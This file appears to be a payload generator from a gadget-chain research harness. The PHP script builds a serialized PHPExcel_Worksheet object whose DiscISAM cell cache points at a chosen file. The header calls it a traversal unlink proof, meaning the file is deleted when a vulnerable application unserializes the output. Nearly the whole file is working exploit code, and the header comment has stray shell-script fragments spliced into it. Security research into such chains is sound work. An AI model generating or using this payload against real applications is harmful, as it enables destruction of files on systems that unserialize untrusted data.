<?php
/**
 * PHP deserialization-chain payload generator
 * project: phpexcel  chain: fd-worksheet-discisam
 * chain: FD-3 Worksheet->DiscISAM traversal unlink proof HUNT_FD_PHPEXCEL set -eu PROJ=$(CDPATH= cd -- "$(dirname "$0")/../.." && pwd) cd "$PROJ" PHP=/data/phpggc-hunt/bin/php
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fd-worksheet-discisam.php > payload.ser
 */

namespace {
#[\AllowDynamicProperties]
class PHPExcel_Worksheet {
    public $parent;
    public $cellCollection;
    public $rowDimensions;
    public $defaultRowDimension;
    public $columnDimensions;
    public $defaultColumnDimension;
    public $drawingCollection;
    public $chartCollection;
    public $title;
    public $sheetState;
    public $pageSetup;
    public $pageMargins;
    public $headerFooter;
    public $sheetView;
    public $protection;
    public $styles;
    public $conditionalStylesCollection;
    public $cellCollectionIsSorted;
    public $breaks;
    public $mergeCells;
    public $protectedCells;
    public $autoFilter;
    public $freezePane;
    public $showGridlines;
    public $printGridlines;
    public $showRowColHeaders;
    public $showSummaryBelow;
    public $showSummaryRight;
    public $comments;
    public $activeCell;
    public $selectedCells;
    public $cachedHighestColumn;
    public $cachedHighestRow;
    public $rightToLeft;
    public $hyperlinkCollection;
    public $dataValidationCollection;
    public $tabColor;
    public $dirty;
    public $hash;
    public $codeName;
}

#[\AllowDynamicProperties]
class PHPExcel_CachedObjectStorage_DiscISAM {
    public $fileName;
    public $fileHandle;
    public $cacheDirectory;
    public $parent;
    public $currentObject;
    public $currentObjectID;
    public $currentCellIsDirty;
    public $cellCache;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('PHPExcel_Worksheet'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00PHPExcel_Worksheet\x00parent", "\x00PHPExcel_Worksheet\x00cellCollection", "\x00PHPExcel_Worksheet\x00rowDimensions", "\x00PHPExcel_Worksheet\x00defaultRowDimension", "\x00PHPExcel_Worksheet\x00columnDimensions", "\x00PHPExcel_Worksheet\x00defaultColumnDimension", "\x00PHPExcel_Worksheet\x00drawingCollection", "\x00PHPExcel_Worksheet\x00chartCollection", "\x00PHPExcel_Worksheet\x00title", "\x00PHPExcel_Worksheet\x00sheetState", "\x00PHPExcel_Worksheet\x00pageSetup", "\x00PHPExcel_Worksheet\x00pageMargins", "\x00PHPExcel_Worksheet\x00headerFooter", "\x00PHPExcel_Worksheet\x00sheetView", "\x00PHPExcel_Worksheet\x00protection", "\x00PHPExcel_Worksheet\x00styles", "\x00PHPExcel_Worksheet\x00conditionalStylesCollection", "\x00PHPExcel_Worksheet\x00cellCollectionIsSorted", "\x00PHPExcel_Worksheet\x00breaks", "\x00PHPExcel_Worksheet\x00mergeCells", "\x00PHPExcel_Worksheet\x00protectedCells", "\x00PHPExcel_Worksheet\x00autoFilter", "\x00PHPExcel_Worksheet\x00freezePane", "\x00PHPExcel_Worksheet\x00showGridlines", "\x00PHPExcel_Worksheet\x00printGridlines", "\x00PHPExcel_Worksheet\x00showRowColHeaders", "\x00PHPExcel_Worksheet\x00showSummaryBelow", "\x00PHPExcel_Worksheet\x00showSummaryRight", "\x00PHPExcel_Worksheet\x00comments", "\x00PHPExcel_Worksheet\x00activeCell", "\x00PHPExcel_Worksheet\x00selectedCells", "\x00PHPExcel_Worksheet\x00cachedHighestColumn", "\x00PHPExcel_Worksheet\x00cachedHighestRow", "\x00PHPExcel_Worksheet\x00rightToLeft", "\x00PHPExcel_Worksheet\x00hyperlinkCollection", "\x00PHPExcel_Worksheet\x00dataValidationCollection", "\x00PHPExcel_Worksheet\x00tabColor", "\x00PHPExcel_Worksheet\x00dirty", "\x00PHPExcel_Worksheet\x00hash", "\x00PHPExcel_Worksheet\x00codeName"];
setp($v1, "parent", null);
$v3 = (new \ReflectionClass('PHPExcel_CachedObjectStorage_DiscISAM'))->newInstanceWithoutConstructor();
$v3->__props = ["\x00PHPExcel_CachedObjectStorage_DiscISAM\x00fileName", "\x00PHPExcel_CachedObjectStorage_DiscISAM\x00fileHandle", "\x00PHPExcel_CachedObjectStorage_DiscISAM\x00cacheDirectory", "\x00*\x00parent", "\x00*\x00currentObject", "\x00*\x00currentObjectID", "\x00*\x00currentCellIsDirty", "\x00*\x00cellCache"];
setp($v3, "fileName", "/data/phpggc-hunt/projects/phpexcel/exh/work/fd-worksheet-discisam-target.txt");
setp($v3, "fileHandle", 42);
setp($v3, "cacheDirectory", null);
setp($v3, "parent", null);
setp($v3, "currentObject", null);
setp($v3, "currentObjectID", null);
setp($v3, "currentCellIsDirty", true);
setp($v3, "cellCache", []);
setp($v1, "cellCollection", $v3);
setp($v1, "rowDimensions", []);
setp($v1, "defaultRowDimension", null);
setp($v1, "columnDimensions", []);
setp($v1, "defaultColumnDimension", null);
setp($v1, "drawingCollection", null);
setp($v1, "chartCollection", []);
setp($v1, "title", "hunt");
setp($v1, "sheetState", null);
setp($v1, "pageSetup", null);
setp($v1, "pageMargins", null);
setp($v1, "headerFooter", null);
setp($v1, "sheetView", null);
setp($v1, "protection", null);
setp($v1, "styles", []);
setp($v1, "conditionalStylesCollection", []);
setp($v1, "cellCollectionIsSorted", false);
setp($v1, "breaks", []);
setp($v1, "mergeCells", []);
setp($v1, "protectedCells", []);
setp($v1, "autoFilter", null);
setp($v1, "freezePane", "");
setp($v1, "showGridlines", true);
setp($v1, "printGridlines", false);
setp($v1, "showRowColHeaders", true);
setp($v1, "showSummaryBelow", true);
setp($v1, "showSummaryRight", true);
setp($v1, "comments", []);
setp($v1, "activeCell", "A1");
setp($v1, "selectedCells", "A1");
setp($v1, "cachedHighestColumn", "A");
setp($v1, "cachedHighestRow", 1);
setp($v1, "rightToLeft", false);
setp($v1, "hyperlinkCollection", []);
setp($v1, "dataValidationCollection", []);
setp($v1, "tabColor", null);
setp($v1, "dirty", true);
setp($v1, "hash", null);
setp($v1, "codeName", null);

echo hunt_ws($v1);
}
